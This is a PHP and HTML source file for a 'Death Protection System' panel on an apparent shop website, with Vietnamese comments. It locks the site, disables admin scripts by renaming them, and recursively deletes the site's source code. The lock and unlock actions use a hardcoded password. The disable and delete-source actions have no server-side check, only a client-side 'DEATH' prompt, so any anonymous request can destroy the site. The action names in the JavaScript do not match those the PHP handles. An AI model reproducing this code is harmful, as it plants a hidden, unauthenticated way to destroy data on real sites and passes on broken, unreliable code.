<?php
session_start();

// Cấu hình bảo mật
define('DEATH_PASSWORD', 'deathdeathdeath');
define('DEATH_LOG_FILE', '../logs/death_protection.log');

// Tạo thư mục logs nếu chưa có
if (!file_exists('../logs')) {
    mkdir('../logs', 0755, true);
}

// Hàm ghi log
function writeDeathLog($action, $details = '') {
    $log_entry = date('Y-m-d H:i:s') . " | " . $_SERVER['REMOTE_ADDR'] . " | " . $action . " | " . $details . "\n";
    file_put_contents(DEATH_LOG_FILE, $log_entry, FILE_APPEND | LOCK_EX);
}

// Hàm kiểm tra trạng thái khóa
function isWebsiteLocked() {
    return file_exists('../logs/website_locked.txt');
}

// Hàm khóa website
function lockWebsite() {
    file_put_contents('../logs/website_locked.txt', date('Y-m-d H:i:s'));
    writeDeathLog('WEBSITE_LOCKED', 'Website has been locked');
}

// Hàm mở khóa website
function unlockWebsite() {
    if (file_exists('../logs/website_locked.txt')) {
        unlink('../logs/website_locked.txt');
        writeDeathLog('WEBSITE_UNLOCKED', 'Website has been unlocked');
        return true;
    }
    return false;
}

// Hàm vô hiệu hóa chức năng hàng loạt
function disableBulkFunctions() {
    $files_to_disable = [
        '../admin/bulk_upload.php',
        '../admin/delete_product_image.php',
        '../admin/update_prices.php'
    ];
    
    foreach ($files_to_disable as $file) {
        if (file_exists($file)) {
            rename($file, $file . '.disabled');
            writeDeathLog('BULK_FUNCTIONS_DISABLED', $file);
        }
    }
}

// Hàm vô hiệu hóa chức năng cấu hình
function disableConfigFunctions() {
    $files_to_disable = [
        '../admin/settings.php',
        '../admin/categories.php',
        '../admin/materials.php',
        '../admin/tags.php'
    ];
    
    foreach ($files_to_disable as $file) {
        if (file_exists($file)) {
            rename($file, $file . '.disabled');
            writeDeathLog('CONFIG_FUNCTIONS_DISABLED', $file);
        }
    }
}

// Hàm xóa source code
function deleteSourceCode() {
    $exclude_files = [
        'death_system',
        '../logs',
        '../uploads',
        '../assets/images',
        '../lib'
    ];
    
    function deleteDirectory($dir, $exclude) {
        if (!is_dir($dir)) return;
        
        $files = scandir($dir);
        foreach ($files as $file) {
            if ($file == '.' || $file == '..') continue;
            
            $path = $dir . '/' . $file;
            $skip = false;
            
            foreach ($exclude as $exclude_path) {
                if (strpos($path, $exclude_path) !== false) {
                    $skip = true;
                    break;
                }
            }
            
            if ($skip) continue;
            
            if (is_dir($path)) {
                deleteDirectory($path, $exclude);
                rmdir($path);
            } else {
                unlink($path);
            }
        }
    }
    
    deleteDirectory('..', $exclude_files);
    writeDeathLog('SOURCE_CODE_DELETED', 'All source code has been deleted');
}

// Xử lý AJAX requests
if (isset($_POST['action'])) {
    $response = ['success' => false, 'message' => ''];
    
    switch ($_POST['action']) {
        case 'check_lock':
            $response['locked'] = isWebsiteLocked();
            $response['success'] = true;
            break;
            
        case 'lock_website':
            if (isset($_POST['password']) && $_POST['password'] === DEATH_PASSWORD) {
                lockWebsite();
                $response['success'] = true;
                $response['message'] = 'Website has been locked successfully';
            } else {
                $response['message'] = 'Invalid password';
            }
            break;
            
        case 'unlock_website':
            if (isset($_POST['password']) && $_POST['password'] === DEATH_PASSWORD) {
                if (unlockWebsite()) {
                    $response['success'] = true;
                    $response['message'] = 'Website has been unlocked successfully';
                } else {
                    $response['message'] = 'Website is not locked';
                }
            } else {
                $response['message'] = 'Invalid password';
            }
            break;
            
        case 'disable_bulk':
            disableBulkFunctions();
            $response['success'] = true;
            $response['message'] = 'Bulk functions have been disabled';
            break;
            
        case 'disable_config':
            disableConfigFunctions();
            $response['success'] = true;
            $response['message'] = 'Configuration functions have been disabled';
            break;
            
        case 'delete_source':
            deleteSourceCode();
            $response['success'] = true;
            $response['message'] = 'Source code has been deleted';
            break;
    }
    
    header('Content-Type: application/json');
    echo json_encode($response);
    exit;
}
?>

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Death Protection System</title>
    <style>
        body {
            font-family: 'Courier New', monospace;
            background: #000;
            color: #00ff00;
            margin: 0;
            padding: 20px;
            overflow: hidden;
        }
        
        .death-panel {
            position: fixed;
            top: 50%;
            left: 50%;
            transform: translate(-50%, -50%);
            background: #111;
            border: 2px solid #ff0000;
            padding: 30px;
            border-radius: 10px;
            box-shadow: 0 0 50px #ff0000;
            z-index: 9999;
            min-width: 400px;
        }
        
        .death-title {
            text-align: center;
            font-size: 24px;
            margin-bottom: 30px;
            color: #ff0000;
            text-shadow: 0 0 10px #ff0000;
        }
        
        .death-button {
            background: #ff0000;
            color: #000;
            border: none;
            padding: 15px 25px;
            margin: 10px 5px;
            border-radius: 5px;
            cursor: pointer;
            font-weight: bold;
            font-size: 14px;
            transition: all 0.3s;
        }
        
        .death-button:hover {
            background: #cc0000;
            box-shadow: 0 0 20px #ff0000;
        }
        
        .death-button.danger {
            background: #800000;
        }
        
        .death-button.danger:hover {
            background: #600000;
        }
        
        .death-input {
            background: #000;
            border: 1px solid #ff0000;
            color: #00ff00;
            padding: 10px;
            margin: 10px 0;
            width: 100%;
            box-sizing: border-box;
        }
        
        .death-message {
            margin: 15px 0;
            padding: 10px;
            border-radius: 5px;
            text-align: center;
        }
        
        .death-message.success {
            background: #004400;
            border: 1px solid #00ff00;
        }
        
        .death-message.error {
            background: #440000;
            border: 1px solid #ff0000;
        }
        
        .confirmation-dialog {
            display: none;
            position: fixed;
            top: 0;
            left: 0;
            width: 100%;
            height: 100%;
            background: rgba(0, 0, 0, 0.8);
            z-index: 10000;
        }
        
        .confirmation-content {
            position: absolute;
            top: 50%;
            left: 50%;
            transform: translate(-50%, -50%);
            background: #000;
            border: 2px solid #ff0000;
            padding: 30px;
            border-radius: 10px;
            text-align: center;
        }
        
        .matrix-bg {
            position: fixed;
            top: 0;
            left: 0;
            width: 100%;
            height: 100%;
            z-index: -1;
            opacity: 0.1;
        }
        
        .matrix-char {
            position: absolute;
            color: #00ff00;
            font-size: 20px;
            animation: fall 3s linear infinite;
        }
        
        @keyframes fall {
            0% { transform: translateY(-100vh); }
            100% { transform: translateY(100vh); }
        }
    </style>
</head>
<body>
    <div class="matrix-bg" id="matrixBg"></div>
    
    <div class="death-panel" id="deathPanel">
        <div class="death-title">☠️ DEATH PROTECTION SYSTEM ☠️</div>
        
        <div id="lockStatus"></div>
        
        <div style="margin: 20px 0;">
            <input type="password" id="deathPassword" class="death-input" placeholder="Enter death password">
        </div>
        
        <div style="text-align: center;">
            <button class="death-button" onclick="lockWebsite()">🔒 LOCK WEBSITE</button>
            <button class="death-button" onclick="unlockWebsite()">🔓 UNLOCK WEBSITE</button>
        </div>
        
        <hr style="border-color: #ff0000; margin: 30px 0;">
        
        <div style="text-align: center;">
            <button class="death-button danger" onclick="confirmAction('disableBulk')">🚫 DISABLE BULK FUNCTIONS</button>
            <button class="death-button danger" onclick="confirmAction('disableConfig')">⚙️ DISABLE CONFIG FUNCTIONS</button>
            <button class="death-button danger" onclick="confirmAction('deleteSource')">💀 DELETE SOURCE CODE</button>
        </div>
        
        <div id="deathMessage"></div>
    </div>
    
    <div class="confirmation-dialog" id="confirmationDialog">
        <div class="confirmation-content">
            <h3 style="color: #ff0000;">⚠️ FINAL WARNING ⚠️</h3>
            <p id="confirmationText"></p>
            <div style="margin: 20px 0;">
                <input type="text" id="confirmationInput" class="death-input" placeholder="Type 'DEATH' to confirm">
            </div>
            <div>
                <button class="death-button" onclick="executeAction()">EXECUTE</button>
                <button class="death-button" onclick="cancelAction()">CANCEL</button>
            </div>
        </div>
    </div>

    <script>
        let currentAction = '';
        let confirmationCount = 0;
        
        // Tạo hiệu ứng Matrix
        function createMatrixEffect() {
            const bg = document.getElementById('matrixBg');
            const chars = '01アイウエオカキクケコサシスセソタチツテトナニヌネノハヒフヘホマミムメモヤユヨラリルレロワヲン';
            
            setInterval(() => {
                const char = document.createElement('div');
                char.className = 'matrix-char';
                char.textContent = chars[Math.floor(Math.random() * chars.length)];
                char.style.left = Math.random() * 100 + '%';
                char.style.animationDelay = Math.random() * 3 + 's';
                bg.appendChild(char);
                
                setTimeout(() => {
                    if (char.parentNode) {
                        char.parentNode.removeChild(char);
                    }
                }, 3000);
            }, 100);
        }
        
        function checkLockStatus() {
            fetch('index.php', {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/x-www-form-urlencoded',
                },
                body: 'action=check_lock'
            })
            .then(response => response.json())
            .then(data => {
                const statusDiv = document.getElementById('lockStatus');
                if (data.locked) {
                    statusDiv.innerHTML = '<div class="death-message error">🔒 WEBSITE IS LOCKED</div>';
                } else {
                    statusDiv.innerHTML = '<div class="death-message success">🔓 WEBSITE IS UNLOCKED</div>';
                }
            });
        }
        
        function lockWebsite() {
            const password = document.getElementById('deathPassword').value;
            if (!password) {
                showMessage('Please enter password', 'error');
                return;
            }
            
            fetch('index.php', {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/x-www-form-urlencoded',
                },
                body: `action=lock_website&password=${encodeURIComponent(password)}`
            })
            .then(response => response.json())
            .then(data => {
                showMessage(data.message, data.success ? 'success' : 'error');
                if (data.success) {
                    checkLockStatus();
                }
            });
        }
        
        function unlockWebsite() {
            const password = document.getElementById('deathPassword').value;
            if (!password) {
                showMessage('Please enter password', 'error');
                return;
            }
            
            fetch('index.php', {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/x-www-form-urlencoded',
                },
                body: `action=unlock_website&password=${encodeURIComponent(password)}`
            })
            .then(response => response.json())
            .then(data => {
                showMessage(data.message, data.success ? 'success' : 'error');
                if (data.success) {
                    checkLockStatus();
                }
            });
        }
        
        function confirmAction(action) {
            currentAction = action;
            confirmationCount = 0;
            
            const messages = {
                'disableBulk': 'Are you sure you want to disable bulk functions?',
                'disableConfig': 'Are you sure you want to disable configuration functions?',
                'deleteSource': 'Are you sure you want to DELETE ALL SOURCE CODE? This action cannot be undone!'
            };
            
            document.getElementById('confirmationText').textContent = messages[action];
            document.getElementById('confirmationDialog').style.display = 'block';
            document.getElementById('confirmationInput').value = '';
        }
        
        function executeAction() {
            const input = document.getElementById('confirmationInput').value;
            
            if (input !== 'DEATH') {
                showMessage('Invalid confirmation. Type "DEATH" to confirm.', 'error');
                return;
            }
            
            confirmationCount++;
            
            if (confirmationCount < 3) {
                document.getElementById('confirmationText').textContent = 
                    `Confirmation ${confirmationCount}/3. Type "DEATH" again to continue.`;
                document.getElementById('confirmationInput').value = '';
                return;
            }
            
            // Thực hiện hành động
            fetch('index.php', {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/x-www-form-urlencoded',
                },
                body: `action=${currentAction}`
            })
            .then(response => response.json())
            .then(data => {
                showMessage(data.message, data.success ? 'success' : 'error');
                document.getElementById('confirmationDialog').style.display = 'none';
                
                if (data.success && currentAction === 'deleteSource') {
                    setTimeout(() => {
                        alert('Source code has been deleted. The website will be unavailable.');
                        window.location.reload();
                    }, 2000);
                }
            });
        }
        
        function cancelAction() {
            document.getElementById('confirmationDialog').style.display = 'none';
            currentAction = '';
            confirmationCount = 0;
        }
        
        function showMessage(message, type) {
            const messageDiv = document.getElementById('deathMessage');
            messageDiv.innerHTML = `<div class="death-message ${type}">${message}</div>`;
            
            setTimeout(() => {
                messageDiv.innerHTML = '';
            }, 5000);
        }
        
        // Khởi tạo hiệu ứng Matrix và kiểm tra trạng thái
        createMatrixEffect();
        checkLockStatus();
    </script>
</body>
</html> 